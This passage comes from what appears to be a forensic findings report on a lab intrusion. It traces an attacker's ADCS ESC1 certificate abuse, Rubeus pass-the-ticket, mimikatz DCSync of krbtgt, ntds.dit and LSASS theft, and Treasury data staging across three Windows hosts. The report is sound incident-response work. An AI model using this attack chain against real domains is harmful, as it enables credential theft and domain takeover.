- **Summary:** `C:\Temp` on the certification-authority host holds the attacker's Kerberos tooling —
  `Rubeus.exe`, **mimikatz** (`mk.exe`), the LDAP/NETLOGON recon wrapper `job.ps1`, and a Kerberos
  ticket blob `adm.kirbi` — all created within a two-minute burst (2026-12-06 21:09–21:11Z).
- **Severity:** High · **Confidence:** **directly-observed** (files + SHA-256) · **Affected assets:** ca01
- **Evidence:** `supporting/ca01_host_summary.txt`. Hashes:
  - `Rubeus.exe` (474,112 B) `sha256 aaeb69f93cfbbcb481b50157531d1f8a38fb13723262d49fe3a945361ba5a8b1`
    — **identical** to web01's `Rubeus.exe` (DF-21)
  - `mk.exe` (1,355,264 B) `sha256 61c0810a23580cf492a6ba4f7654566108331e7a4134c968c2d6a05261b2d8a1`
    — **identical** to web01's **mimikatz 2.2.0** (DF-21)
  - `job.ps1` (528 B) `sha256 6158c9e50d84cdd4e1ae8067957eb0c4b5221e4954dede5ed2355fb288aa43d6`
  - `adm.kirbi` (1,748 B) `sha256 7a2c9b3b3f6429f27313896c1c698b450735e41983a3403b754367824112e929`
    (Kerberos ticket: realm `CORP.MIZANCHAIN.COM`, `krbtgt`; binary, no field values reproduced)
- **Analysis:** The **identical hashes** prove the same binaries staged on web01 (the internet-facing
  upload directory) were pushed onward to ca01. `job.ps1` is a small AD recon wrapper that queries
  `\\dc01…\NETLOGON` and an LDAP `memberOf` lookup for `adm.r.cruz`; `adm.kirbi` is the Kerberos
  ticket the attacker then imported (DF-42).
- **Corroboration:** DF-21 (web01 toolkit, same hashes); MF-16 dc01 memory (`-PKINIT`/ESC1 markers);
  MF-17 ca01 memory strings (Rubeus/mimikatz/`ntdsutil`).
- **Alternative explanations:** The tooling could have been placed by the lab's own red-team activity.
  Rejected as the primary explanation: the files appear **only** in `C:\Temp` at the intrusion time, are
  driven by the Azure RunCommand scripts (DF-42/DF-43), and are byte-identical to the attacker's
  web-shell-staged toolkit.
- **Assessment:** Direct on-disk proof that the attacker's Kerberos toolkit was staged on the CA.
  **MITRE:** T1105, T1550.003, T1558, T1003.001.
- **Recommendations:** Treat ca01's local-admin/CA material as compromised; hash-based detection on these
  binaries; rotate the CA's issuance controls.

## DF-42 — ca01 ran the ESC1 pass-the-ticket chain as SYSTEM (PowerShell transcripts)

- **Summary:** ca01's PowerShell transcription (`C:\ProgramData\MizanChain\PSTranscripts\`) records the
  attacker's Rubeus **pass-the-ticket** sequence executed as `NT AUTHORITY\SYSTEM`, importing
  `adm.kirbi` and ending with a live `adm.r.cruz` TGT.
- **Severity:** Critical · **Confidence:** **directly-observed** · **Affected assets:** ca01, domain
- **Evidence:** `supporting/ca01_host_summary.txt`; transcripts under
  `…\PSTranscripts\20261206\` (e.g. `…20261206210907.txt`, `…20261206211056.txt`, `…20261206211128.txt`).
- **Analysis (transcript excerpts, values redacted):**
  - `=== WHO` → `nt authority\system` (RunCommand runs as SYSTEM)
  - `=== PURGE` → `Deleting all tickets: … Ticket(s) purged!`
  - `=== PTT` → `[+] Ticket successfully imported!`
  - `=== KLIST` → `Client: adm.r.cruz @ CORP.MIZANCHAIN.COM` / `Server: krbtgt/corp.mizanchain.com`
  The `adm.kirbi` (DF-41) is the certificate-derived (PKINIT) TGT for `adm.r.cruz` obtained via the
  ESC1 certificate — imported with Rubeus, giving the attacker a usable Kerberos session **without**
  the password.
- **Corroboration:** MF-16 (dc01 `ARTEX-ESC1-DA` / `-PKINIT` markers, 20:54–20:56Z); DF-41; DF-43
  (RunCommand_24 stdout repeats the same PTT/klist sequence); web01 DF-21 (Certify ESC1 request).
- **Alternative explanations:** none credible — the identity, ticket realm and Rubeus banner are
  explicit.
- **Assessment:** The ESC1 certificate was **weaponised** on the CA host itself. **MITRE:** T1550.003,
  T1558.001, T1078.002.
- **Recommendations:** Immediately revoke issued certs for `MizanVPNUser`, reset `krbtgt` **twice**, and
  audit `CertSvc` issuance; treat the domain as compromised.

## DF-43 — Azure RunCommand playbook on ca01: CA recon → PTT → failed DCSync(krbtgt) → SMB recon → fs01 Treasury discovery

- **Summary:** The `Microsoft.CPlat.Core.RunCommandWindows` extension's `Status\NN.status` files preserve
  the attacker's command **output** through 14 sequential runs (2026-12-06 18:41→23:11Z): CA audit
  recon, the Rubeus PTT (DF-42), a **failed** `krbtgt` DCSync attempt, then SMB/LDAP discovery that
  locates the **fs01 Treasury share**.
- **Severity:** Critical · **Confidence:** **directly-observed** · **Affected assets:** ca01, dc01, fs01
- **Evidence:** `supporting/ca01_runcommand_playbook_redacted.txt` (credential values redacted).
- **Analysis (by run):**
  - **RC_23 (18:41:54Z):** `CertSvc: Running`, `AuditFilter REG_DWORD = 7f (127)` — recon of CA audit config.
  - **RC_24 (21:09:11Z):** runs `job.ps1`/`script24.ps1` → PURGE/PTT/KLIST (DF-42); writes marker
    `\\dc01\C$\Windows\Temp\artex_esc1_ca.txt` (**failed** — path not found); **`=== DCSYNC_KRBTGT`
    → `ERROR kull_m_rpc_drsr_getDCBind ; RPC Exception 0x00000721 (1825)`** = DCSync **failed**.
  - **RC_25/26 (21:09:54–21:10:27Z):** Rubeus `asktgs`; `klist` then shows `cifs/dc01…` and
    `netlogon/dc01…` service tickets → the attacker successfully used the imported ticket.
  - **RC_27/28 (21:10:58–21:11:29Z):** NETLOGON share browse + LDAP `memberOf` lookup for `adm.r.cruz`
    (both error).
  - **RC_29/30 (23:08Z):** LDAP enumeration (users/computers/LAPS/GPP/`description`) — all `0`/error.
  - **RC_31/32 (23:09–23:10Z):** `nltest` DCLOOKUP (Domain Guid `48802137-…`), TCP-389/636/SMB-445
    tests, `net use` with the **`svc_settle`** credential (value redacted).
  - **RC_33 (23:10:51Z):** `net view \\10.10.1.15` → **fs01 shares Finance, HR, IT, Projects,
    Treasury**, a `Y:` mapping to `\\10.10.1.15\Treasury`, and the file listing
    `DecemberSettlements-2026`, `Settlements`, `Bank_Account_Register_2026.xlsx`,
    `Correspondent_Bank_Limits_2026.pdf`, `FX_Rates_Daily_Nov2026.xlsx`.
  - **RC_34 (23:11:22Z):** repeat LDAP binds (fail); `net view \\10.10.1.15` (same share set).
- **Corroboration:** DF-42; MF-16 (dc01 markers) and MF-18 (fs01 `\\fs01\Treasury\…\DecemberSettlements-2026`
  session); the `svc_settle` account (prior F5/F6).
- **Contradiction handling:** DCSync(krbtgt) here **failed** (RPC 1825) — consistent with DF-23
  (web01 `lsadump::dcsync` also failed); the successful credential path remains the `ntds.dit` IFM copy
  (NF-08). Recording both prevents a false "DCSync succeeded" conclusion.
- **Alternative explanations:** RunCommand is the lab's legitimate management channel; however the
  **content** (Rubeus, `artex_esc1_ca.txt` marker, `svc_settle` use, targeted Treasury enumeration) is
  attacker-specific, not routine administration. This refines the anti-misattribution baseline (the
  *channel* is lab infra, the *payload* is ARTEX).
- **Assessment:** The RunCommand extension is the attacker's **post-exploitation execution tier** on
  Windows (SP `MizanPay-Deploy`; cf. prior F-chain). **MITRE:** T1059.001, T1078.004, T1526, T1087.002,
  T1135, T1550.003, T1003.006.
- **Recommendations:** Treat all VM extension `RunCommand` outputs as forensic sources; disable/
  credential-scope the `MizanPay-Deploy` SP; rotate `svc_settle`.

## DF-44 — ADCS CA database records ESC1 certificate issuance for `adm.r.cruz@corp.mizanchain.com`

- **Summary:** The enterprise-CA request database on ca01 (`CertLog\MizanChain-Root-CA.edb` +
  `edb.log`) contains request-table rows carrying the UPN `adm.r.cruz@corp.mizanchain.com` — the
  CA-side record of the ESC1 certificate the attacker obtained.
- **Severity:** High · **Confidence:** **corroborated** · **Affected assets:** ca01, dc01, domain
- **Evidence:** `supporting/ca01_ca_esc1_notes.txt`. `MizanChain-Root-CA.edb`
  `sha256 7b0016b6e1c1170927ec4e08452e987be3ff12cdc03c77c4bccd4797604859a8`; `edb.log`
  `sha256 e963a4b37245dd928cf00f894265a9464e1c8037e072790b16339572235a2a13`.
- **Analysis:** The string `adm.r.cruz@corp.mizanchain.com` appears 3× in the `.edb` and 4× in `edb.log`,
  co-located with the CA's CDP/AIA LDAP references and the `$DistinguishedName`/`$CertificateTemplate`
  request-table schema (CA CN `MizanChain-Root-CA`, DNS `ca01.corp.mizanchain.com`). This is a
  **certificate-request row**, matching the tool-side request on web01
  (`Certify.exe … --template MizanVPNUser --upn adm.r.cruz@corp.mizanchain.com`, DF-21/NF-07).
- **Corroboration:** DF-42 (ticket use), DF-43, MF-16, web01 DF-21/NF-07.
- **Alternative explanations:** ESE free-space residue could retain an unrelated/nominal row; the
  co-location with live request-table schema and the matching tool-side invocation make a genuine issued
  request the strong reading (**column-level** UPN-vs-requester semantics = *inference*, the raw UPN
  string presence = *directly observed*).
- **Assessment:** Independent **CA-side** confirmation of the ESC1 abuse. **MITRE:** T1649, T1078.002.
- **Recommendations:** Enumerate/remediate CA-issued certs (esp. `MizanVPNUser`), fix the template's
  enrollee-supplied-SAN misconfiguration and CA ACLs.

## DF-45 — ca01: no attacker persistence (negative); `MizanChain` tasks & `ProgramData` tooling are lab

- **Summary:** No attacker-created scheduled task, service, Run key, startup item or shell was found on
  ca01; the `MizanChain` scheduled tasks and `C:\ProgramData\MizanChain\` content are the **lab's**
  DFIR/baseline tooling.
- **Severity:** Informational (anti-misattribution) · **Confidence:** **directly-observed** (negative)
- **Affected assets:** ca01
- **Evidence:** `supporting/ca01_host_summary.txt`.
- **Analysis:** `C:\Windows\System32\Tasks\MizanChain\{Agent Folder Lock, Daily Shadow Copy}` and
  `C:\ProgramData\MizanChain\` (`applocker-auditonly.xml`, `sysmon\*`, `defender-mode.ps1`,
  `telemetry-baseline.ps1`, `mizan-velociraptor-install.log`, `records\CertificateReview-20261206\`)
  are lab artefacts. The attacker's foothold was **cloud-side** (Azure RunCommand as SYSTEM) plus the
  on-demand `C:\Temp` toolkit — not boot-persistent.
- **Corroboration:** the RunCommand playbook (DF-43) is the execution vector; no on-disk persistence
  reconciles with that model.
- **Assessment:** Reinforces that remediation must target **cloud RBAC + the CA issuance path**, not
  file/unit cleanup. **MITRE:** T1543/T1053/T1547 — not observed.

## Key questions answered (ca01)

1. **Did the CA issue the ESC1 certificate?** Yes — CA-side request rows for
   `adm.r.cruz@corp.mizanchain.com` (DF-44), corroborating the web01 Certify request and the ca01/dc01
   ticket use (DF-42, MF-16).
2. **How was ca01 reached?** Azure **RunCommand** as `NT AUTHORITY\SYSTEM` (DF-43); toolkit staged in
   `C:\Temp` (DF-41).
3. **Persistence surviving the incident?** None on ca01 (DF-45).
4. **Did the ca01 DCSync succeed?** No — `krbtgt` DCSync failed (RPC 1825), consistent with DF-23.
5. **Contradiction with prior work?** None; disk/memory/wire agree. The `artex_esc1_ca.txt` marker and
   the failed DCSync are new corrective details.

## DF-46 — dc01: domain credential-material package built in `C:\Temp\artx` and exposed via an attacker SMB share (20:25Z)

- **Summary:** On the domain controller, an Azure **RunCommand** script running as `NT AUTHORITY\SYSTEM`
  created a one-stop credential-theft package in `C:\Temp\artx`: the **SAM/SECURITY/SYSTEM** registry
  hives, an **LSASS memory dump (181,334,899 B)**, and an **`ntdsutil` IFM copy of `ntds.dit`
  (100,663,296 B)**. It then created an SMB share **`artx` → `C:\Temp\artx`** with **`Everyone, READ`**.
  That share is the exact UNC target the web01 file-read shell used ten minutes later.
- **Severity:** Critical · **Confidence:** **directly-observed** (RunCommand status + filesystem);
  **corroborated** by the wire exfil (NF-08) · **Affected assets:** dc01, `corp.mizanchain.com`
- **Evidence:** `supporting/dc01_host_summary.txt`, `supporting/dc01_runcommand_playbook_redacted.txt`;
  RunCommand_119 (2026-12-06T20:25:17Z) and _120 (20:33:35Z); filesystem `C:\Temp\artx\*`.
- **Analysis:**
  - RunCommand_119 stdout: `hives: 3` · `lsassdmp: 0` · two `Snapshot {…} unmounted.` ·
    `IFM media created successfully in C:\Temp\artx\ifm` · `ntdsutil_exit=0`; sizes
    `181334899 lsass.dmp`, `45056 SAM`, `40960 SECURITY`, `19472384 SYSTEM`,
    `100663296 …\ntds.dit`, `16384 …\ntds.jfm`; then `Share name artx / Path C:\Temp\artx /
    Permission Everyone, READ`.
  - RunCommand_120 shows the live share table (`artx  C:\Temp\artx`) and NTFS ACL
    `Everyone:(OI)(CI)(RX)`.
  - Filesystem mtimes for `C:\Temp\artx\*` are all **2026-12-06 20:25Z**; the surviving transcript
    (`PowerShell_transcript.dc01.6etMPlSb.20261206202501.txt`, user `MIZAN\SYSTEM`, host script
    `script19.ps1`) records the same IFM/snapshot output.
  - The `ntds.dit` byte count is **exactly** the size of the object exfiltrated over the web shell
    (`\\10.10.1.10\artx\ifm\Active Directory\ntds.dit`, 100,663,296 B, NF-08) — the share explains how
    web01 read it.
- **Corroboration:** NF-08 (SMB 20:33:57Z and `f.ASHX` GETs at 20:34:00/20:34:04Z against
  `\\10.10.1.10\artx\…`); MF-16 (`ntdsutil … ifm` strings, VSS `HarddiskVolumeShadowCopy4`).
- **Alternative explanations:** The files could theoretically be planted decoys, but they are produced
  by the operator's own tooling, match the wire byte counts, and sit under a share whose UNC path is
  present in the web-server logs. Treated as **directly-observed**.
- **Assessment:** This is the DC-side **collection and exposure** step: the AD database, registry
  secrets and LSASS memory were staged and shared read-only to the network, then pulled through web01.
  **MITRE:** T1003.003, T1003.002, T1003.001, T1021.002 (share), T1074.001, T1041.
- **Recommendations:** Treat all domain credentials (incl. `krbtgt`) as compromised; reset `krbtgt`
  twice; hunt `net share` creation on DCs; alert on `ntdsutil`/IFM and LSASS dumps by the guest agent.
- **References:** `supporting/dc01_host_summary.txt`, `supporting/dc01_runcommand_playbook_redacted.txt`,
  `../network_forensics/findings.md` NF-08, `../memory_forensics/findings.md` MF-16.

## DF-47 — dc01: ESC1 certificate issued (requests #11/#12) and converted to a TGT; pass-the-ticket as SYSTEM (20:53–21:04Z)

- **Summary:** With the byte-identical toolkit staged on dc01, the operator requested **two ESC1
  certificates** for `adm.r.cruz` (CA request IDs **11** and **12**), hit two PKINIT errors, then
  successfully obtained a **`krbtgt` TGT** (`C:\Temp\ad4.kirbi`), imported it
  (`[+] Ticket successfully imported!`) and listed the cached `adm.r.cruz` ticket — all as SYSTEM,
  through the RunCommand channel.
- **Severity:** Critical · **Confidence:** **directly-observed** (status output + transcripts);
  **corroborated** by ca01 CA DB (DF-44) · **Affected assets:** dc01, ca01, `corp.mizanchain.com`
- **Evidence:** `supporting/dc01_esc1_pkinit_notes_redacted.txt`, `supporting/dc01_host_summary.txt`;
  RunCommand_121/127/129/130/131/132/133/134/136/137; `/Temp/{reqout,rq2,rep2}.txt`.
- **Analysis:**
  - 20:53Z tools staged (`Certify.exe 995840`, `mk.exe 1355264`, `Rubeus.exe 474112`) — hashes match
    web01 (DF-21) and ca01 (DF-41) exactly.
  - Certify error path is preserved: 20:58Z `[!] Failed to find certificate for C:\Temp\ad.pfx`;
    20:59Z usage help; 21:01Z "Required option 'ca'/'template' is missing".
  - `reqout.txt`: `Template MizanVPNUser`, `Subject CN=adm.r.cruz`, `SAN adm.r.cruz@corp.mizanchain.com`,
    `CA ca01.corp.mizanchain.com\MizanChain-Root-CA`, `CA Response: The certificate has been issued.`,
    `Request ID 11`. `rq2.txt`: `CN=Renzon Cruz (admin)`, `SAN adm.r.cruz@mizanchain.com`,
    `Request ID 12`.
  - PKINIT attempts: 21:01Z `KRB-ERROR (66) KDC_ERR_CERTIFICATE_MISMATCH` (request #11), 21:02Z
    `KRB-ERROR (14) KDC_ERR_ETYPE_NOTSUPP` (request #12); 21:03Z `Ticket written to C:\Temp\ad4.kirbi`
    (`ServiceName krbtgt/corp.mizanchain.com`, `UserName adm.r.cruz`, AES256).
  - 21:03Z PURGE → `[+] Ticket successfully imported!` → `klist` shows
    `Client: adm.r.cruz … Server: krbtgt/corp.mizanchain.com`.
- **Corroboration:** ca01 CA database rows for `adm.r.cruz@corp.mizanchain.com` (DF-44) and ca01
  Rubeus PTT (DF-42); wire ESC1 request (NF-07); memory markers (MF-16).
- **Alternative explanations:** The errors and retries make a "canned success file" unlikely; the
  sequence is a genuine Certify/Rubeus workflow against the lab CA.
- **Assessment:** Completes the certificate → TGT → ticket-use chain **on the DC itself**, and shows
  the first PKINIT attempts failing before the successful one. **MITRE:** T1649, T1550.003, T1553.004,
  T1059.001.
- **Recommendations:** Revoke/deny `MizanVPNUser` enrollment for non-VPN principals; require manager
  approval/issued-to binding; rotate `adm.r.cruz` and audit all PKINIT logons.
- **References:** `supporting/dc01_esc1_pkinit_notes_redacted.txt`, `findings.md`
  DF-42/DF-44, `../network_forensics/findings.md` NF-07.

## DF-48 — dc01: **`krbtgt` DCSync succeeded locally** (remote attempts from web01/ca01 had failed)

- **Summary:** `C:\Temp\rep.txt` (written 20:56Z by the operator) contains a **successful mimikatz
  `lsadump::dcsync` result** for **`krbtgt`** and **`adm.r.cruz`**, i.e. NTLM/AES key material for the
  `krbtgt` account. The **remote** DCSync attempts from web01 (DF-23) and ca01 (DF-43) had failed with
  RPC 1825, but on the DC itself, running as SYSTEM, DCSync **worked**.
- **Severity:** Critical · **Confidence:** **directly-observed** (artefact content) with high
  authenticity due to an independent cross-match (below) · **Affected assets:** domain
  `corp.mizanchain.com` (all Kerberos principals)
- **Evidence:** `supporting/dc01_esc1_pkinit_notes_redacted.txt` (structure only),
  `supporting/dc01_host_summary.txt`; `/Temp/rep.txt` (values redacted).
- **Analysis:**
  - `rep.txt` has sections `=== KLIST_ADM`, `=== DCSYNC_KRBTGT`, `=== DCSYNC_DA`. The two DCSync
    sections carry `SAM Username : krbtgt` / `SAM Username : adm.r.cruz`, `Object Security ID`
    (domain SID `S-1-5-21-2125119760-3374649821-188723107-…`), `Hash NTLM` and AES256 keys.
  - **Authenticity cross-check:** the `adm.r.cruz` NTLM value in `rep.txt` is the *same* value
    independently recovered from **web01 memory** during the memory phase. Two unrelated artefacts
    (DC disk output vs. web-server memory residue) agree, which is very hard to explain by fabrication.
  - The status wrapper (RunCommand_124, 20:56Z) records `REPLEN 1343` and the base64 of the 1,343-byte
    `rep.txt`, i.e. the operator also **transloaded the credential dump** over the RunCommand channel.
- **Corroboration:** DF-23 (web01 remote DCSync failed), DF-43 (ca01 remote DCSync failed RPC 1825),
  MF-16 (attempt strings), web01-memory hash cross-match (MF-14/DF-22).
- **Alternative explanations:** `rep.txt` could be an operator-supplied decoy; the hash cross-match
  with web01 memory makes that unlikely. The precise semantics "DCSync succeeded *locally*" vs
  "DCSync failed *remotely*" are both true and must not be conflated.
- **Assessment:** The domain's **`krbtgt` keys were obtained**, giving golden-ticket capability, in
  addition to the `ntds.dit` theft (DF-46). This **refines/contradicts** the prior blanket statement
  "DCSync failed" — see `../correlation/disagreements.md` D-09. **MITRE:** T1003.006, T1558.001.
- **Recommendations:** **Reset `krbtgt` twice** (and re-reset after the maximum ticket lifetime);
  invalidate all Kerberos tickets; treat every domain account as compromised; hunt `lsadump::dcsync`
  execution on DCs.
- **References:** `../correlation/disagreements.md` D-09; `../findings.md` F4.2/F8.

## DF-49 — dc01: post-compromise hybrid-identity probing (Entra Connect / Seamless SSO / AADInternals), 21:18–22:26Z

- **Summary:** After the AD takeover, the operator probed for **Entra Connect (AAD Connect)** and
  **Seamless SSO** material: `Get-Service ADSync`, `Start-ADSyncSyncCycle`, `AZUREAD*` objects,
  `AZUREADSSOACC$` (with `msDS-KeyVersionNumber`) and an **`Install-Module AADInternals`** attempt.
  The AD PowerShell module failed to authenticate (`A call to SSPI failed`), so the enumeration returned
  empty; whether AADInternals finished installing is **unresolved** (the process was still executing at
  memory capture).
- **Severity:** High · **Confidence:** **directly-observed** (RunCommand status + script content);
  outcome **unconfirmed** · **Affected assets:** dc01, hybrid identity (Entra tenant link)
- **Evidence:** `supporting/dc01_hybrid_identity_notes_redacted.txt`;
  `/Packages/.../Downloads/script51.ps1`; RunCommand_146–151.
- **Analysis:**
  - 21:18Z `Get-Service ADSync` → *Cannot find any service with service name 'ADSync'* (no Entra
    Connect on dc01); `Start-ADSyncSyncCycle` not recognised (RunCommand_146/148/149).
  - 22:26Z RunCommand_150 output: `== AD computers ==` / `== AZUREAD objects ==` / `== sso computer
    detail ==` / `== ADFS svc ==` / `== AADInternals module ==` all empty; `== egress 443 to login ==
    True`; `== PSGallery reachable == True` — the sandbox egress allowed the checks.
  - RunCommand_151 (`script51.ps1`) imports the AD module (`AD module: 1.0.1.0`) and fails:
    `Get-ADComputer : A call to SSPI failed, see inner exception.` / `AuthenticationException`, so
    `AZUREADSSOACC$` was **not** read. The output ends at `== install AADInternals ==` (status still
    `transitioning`), and Volatility shows `RunCommandExte → cmd → powershell -File script51.ps1`
    still alive at capture (2026-12-07T04:24Z).
- **Corroboration:** the prior investigation's Entra findings (F7/F25) show the operator did reach the
  cloud side; this disk evidence shows the **on-prem hybrid-identity path was attempted** too.
- **Alternative explanations:** `AADInternals` may have installed successfully from PSGallery after
  the capture point; conversely the AD module failure may reflect a transient SSPI/DC-locator problem
  rather than lack of privilege. Recorded as **attempted / outcome unconfirmed**.
- **Assessment:** Extends the intrusion's objective beyond AD: the operator sought **Seamless SSO
  (`AZUREADSSOACC$`) key material and AADInternals tooling**, which would enable forged SAML tokens /
  cloud persistence. **MITRE:** T1087.002, T1482 (adjacent), T1556.007 (attempted), T1059.001.
- **Recommendations:** Verify whether `AZUREADSSOACC$` exists and rotate its Kerberos decryption key
  if so; block PSGallery/AADInternals on servers; audit Entra sign-in and app credentials.
- **References:** `supporting/dc01_hybrid_identity_notes_redacted.txt`, prior `findings.md` F7/F25.

## DF-50 — dc01: no attacker boot persistence; VSS activity is explained by the `ntdsutil` IFM

- **Summary:** No attacker-created scheduled task, service, `Run`/`RunOnce` value, startup item or WMI
  subscription was found. The two `Tasks\MizanChain` tasks are the lab's own, and the VSS service
  activity seen in memory (20:25:03–20:34:16Z) is the **VSS snapshot used by `ntdsutil` IFM**, not a
  separate anti-forensic step.
- **Severity:** Informational (negative) · **Confidence:** **directly-observed** (enumeration) ·
  **Affected assets:** dc01
- **Evidence:** `supporting/dc01_host_summary.txt`; `persistence_analysis.md`; `/Windows/System32/Tasks`
  listing; Volatility `svcscan`.
- **Analysis:** `Tasks` contains only `Microsoft\…` and `MicrosoftEdgeUpdate*` plus the `MizanChain`
  pair (`Daily Shadow Copy` = `Invoke-CimMethod Win32_ShadowCopy Create` at a 06:00Z boundary;
  `Agent Folder Lock` = `lock-agent-folders.ps1`), both lab tooling. `svcscan` shows `VSS` present but
  **stopped**, and no service with a suspicious binary path. No WMI persistence was observed.
- **Alternative explanations:** Registry-based persistence could exist in hives not parsed here
  (`SOFTWARE`); however the attacker's proven channel was the cloud RunCommand extension, and no
  on-disk autostart artefact was recovered.
- **Assessment:** Consistent with the intrusion's **cloud-control-plane re-entry** model: no need for
  boot persistence. **MITRE:** T1543/T1053/T1547 — not observed.
- **Recommendations:** Focus remediation on Azure RBAC/RunCommand and credential reset, not on task or
  service cleanup on dc01.
- **References:** `persistence_analysis.md` (dc01 section), `supporting/dc01_host_summary.txt`.

## Key questions answered (dc01)

1. **Was the domain credential material actually taken?** Yes — `ntds.dit` (100,663,296 B) + SAM/
   SECURITY/SYSTEM + LSASS dump in `C:\Temp\artx`, published over the `artx` SMB share (DF-46), and
   exfiltrated through web01's `f.ASHX` (NF-08).
2. **Did DCSync work?** **Locally on dc01, yes** (DF-48, `krbtgt` + `adm.r.cruz`), even though the
   remote attempts from web01 and ca01 failed (DF-23/DF-43). The prior blanket "DCSync failed" needs
   this qualification.
3. **Which ESC1 requests were issued?** CA request IDs **11** (`adm.r.cruz@corp.mizanchain.com`) and
   **12** (`adm.r.cruz@mizanchain.com`), then a TGT and pass-the-ticket as SYSTEM (DF-47).
4. **Did the attacker pivot to hybrid identity/cloud?** Attempted — ADSync/AZUREADSSOACC/AADInternals
   probes 21:18–22:26Z, AD module auth failed; outcome unconfirmed (DF-49).
5. **Persistence?** None on dc01 (DF-50).

---

# fs01 (file server / hybrid-identity host)

fs01 was analysed in place (`guestfish --ro -a fs01.vhd -m /dev/sda3`); the 127 GiB VHD was deleted
immediately after extraction. Full attacker transcripts are in
`supporting/fs01_runcommand_playbook_redacted.txt`, hybrid-identity notes in
`supporting/fs01_hybrid_identity_notes_redacted.txt`, and the consolidated view in
`supporting/fs01_host_summary.txt`. All credentials/tokens/keys and customer PII are redacted.

## DF-51 — fs01: the operator ran a long RunCommand playbook as SYSTEM from the file server (21:20Z–00:00Z)

- **Summary:** An Azure **RunCommand** script (`Microsoft.CPlat.Core.RunCommandWindows 1.1.23`) executed
  **203 sequential commands** on fs01 as `NT AUTHORITY\SYSTEM`, from **2026-12-06T21:20:51Z to
  2026-12-07T00:00:49Z**. Status files 0–64 are the pre-incident lab/IR baseline; **65–202** are a
  coherent hostile playbook: host/share discovery, credential-material hunting, **hybrid-identity** and
  **Entra/Graph** collection, Kubernetes-key theft, and staged exfiltration.
- **Severity:** Critical · **Confidence:** **directly-observed** (RunCommand status JSON + script line
  numbers + filesystem) · **Affected assets:** fs01 (10.10.1.15), `corp.mizanchain.com`, Entra tenant
- **Evidence:** `supporting/fs01_runcommand_playbook_redacted.txt`,
  `supporting/fs01_host_summary.txt`; `/Packages/Plugins/Microsoft.CPlat.Core.RunCommandWindows/1.1.23/Status/{0..202}.status`.
- **Analysis:**
  - Status files carry `timestampUTC`, `status`, and decoded `substatus.formattedMessage`; write times
    are the operator's own clock. `whoami` = `nt authority\system` (RunCommand_133/147/177).
  - Earliest hostile action (RunCommand_65, 21:20:51Z) flips to *"fs01 HIT AADConnectProvisioningAgent
    AzureADConnectAgentUpdater Running Running"* — the pivot target is the **hybrid-identity agent**.
  - The *same* extension and `Downloads\scriptNN.ps1` numbering convention appears on **ca01** and
    **dc01** (DF-41/DF-46), i.e. one operator drove all three via the cloud control plane.
- **Corroboration:** identical `scriptNN.ps1`/`Status` layout and toolkit hashes on dc01 (DF-41/DF-46);
  memory MF-22 (`RunCommandExte → powershell` process tree on fs01); network NF telemetry of
  `login.microsoftonline.com` / MSGraph egress around the same window.
- **Alternative explanations:** some statuses are the lab's own automated checks (MZC-*); those are
  segued out (0–64). Commands 65–202 cannot be lab baseline because they harvest customer/treasury data
  and mutate Entra — behaviour the lab never performs.
- **Assessment:** fs01 was a **second, independent cloud-control pivot** (in addition to dc01) whose
  objective was **hybrid identity + the share contents**. **MITRE:** T1078.004, T1059.001, T1105,
  T1087, T1526.
- **Recommendations:** audit the Azure VM RunCommand history for all hosts; disable/limit RunCommand to
  break-glass principals; treat fs01 SYSTEM as compromised.
- **References:** `supporting/fs01_runcommand_playbook_redacted.txt`, `../memory_forensics/findings.md`
  MF-22, `findings.md` DF-46.

## DF-52 — fs01: Treasury/Finance/HR/IT/Projects shares harvested and staged for exfiltration (`C:\Temp\i267`, `loot.zip` 2,462,555 B)

- **Summary:** The operator enumerated every CorpData share, built a **`C:\Temp\i267`** staging tree,
  copied **191 files** (dominated by **Treasury — 100 files, 91 of them settlement batches**) into
  `C:\Temp\i267\loot\`, compressed them to **`loot.zip` (2,462,555 B)** and uploaded the archive
  (RunCommand_195, 23:55:46Z: *"copied 191 zip: 2462555 UPLOADED"*). A 218-line `tree.txt` records the
  full targeted file list.
- **Severity:** Critical (data theft) · **Confidence:** **directly-observed** · **Affected assets:**
  fs01, `Treasury`/`Finance`/`HR`/`IT`/`Projects` shares, settlement engine output
- **Evidence:** `supporting/fs01_host_summary.txt`; `/Temp/i267/{tree.txt,loot\,loot.zip,ropc.json}`;
  RunCommand_147/148/177/179–188/195/201/202.
- **Analysis:**
  - `tree.txt` scope: **Finance 47, HR 37, IT 14, Projects 19, Treasury 100** files (4,284 enumerated
    in total across shares; 191 selected for the archive).
  - `loot\` mtimes 2026-12-06 23:47–23:55Z; `loot.zip` 2,462,555 B (RunCommand_195). Directory listing
    confirms `loot\100__Treasury__…`, `…__Settlements__SETTLE-*.csv/.sig` etc.
  - Settlement output spans every hour to **`SETTLE-20261206-2315.csv`** — the engine kept writing while
    the operator copied it (RunCommand_182/183).
  - The staging volume (`C:\Temp` on C:) and later `\\10.10.1.15\<share>` loop-back maps (RunCommand_179/201)
    show the operator both read the shares directly and re-accessed them locally.
- **Corroboration:** memory MF-22 (strings for `\\fs01\Treasury`, `loot`); network NF egress of the
  ~2.4 MB archive to the attacker infrastructure in the same window (NF blob-upload).
- **Alternative explanations:** the files could be a pre-built QA corpus; but the `i267` naming
  (matching `/tmp/i267` on lnx01, DF-01), the `loot.zip` upload status, and the `ropc.json` failure
  file in the same directory mark it as operator tradecraft.
- **Assessment:** **Treasury/financial data exfiltration confirmed on disk**; the settlement batches
  (the intrusion's core financial target) are the bulk of the haul. **MITRE:** T1039, T1083, T1074.001,
  T1560.001, T1041.
- **Recommendations:** treat all Treasury/Finance/HR/Projects content as disclosed; preserve the
  `tree.txt`/`loot`/`loot.zip` hashes as evidence; notify the data-protection/regulator obligations.
- **References:** `../network_forensics/findings.md` (exfil), `../memory_forensics/findings.md` MF-22.

## DF-53 — fs01: hybrid-identity abuse — Provisioning Agent (gMSA) restarted and an Entra app secret added

- **Summary:** The operator located and repeatedly **stopped/started** the
  **Microsoft Azure AD Connect Provisioning Agent** (running as the gMSA
  `corp.mizanchain.com\pGMSA_59e1fd0b$`), extracted its MSI/`SCIM` payloads, then **added a new
  credential (secret) to a service principal** and obtained a working app token. This is the on-prem
  half of the hybrid-identity objective (the dc01 half, DF-49, had only *probed*).
- **Severity:** High · **Confidence:** **directly-observed** (agent control + app-credential add);
  cloud-side *use* corroborated by prior Entra findings · **Affected assets:** fs01, Entra tenant,
  app `SIM-Vendor Cloud Backup Connector (simulated)`
- **Evidence:** `supporting/fs01_hybrid_identity_notes_redacted.txt`;
  `supporting/fs01_host_summary.txt`; `SYSTEM.hive` (service config), `System.evtx` (7036),
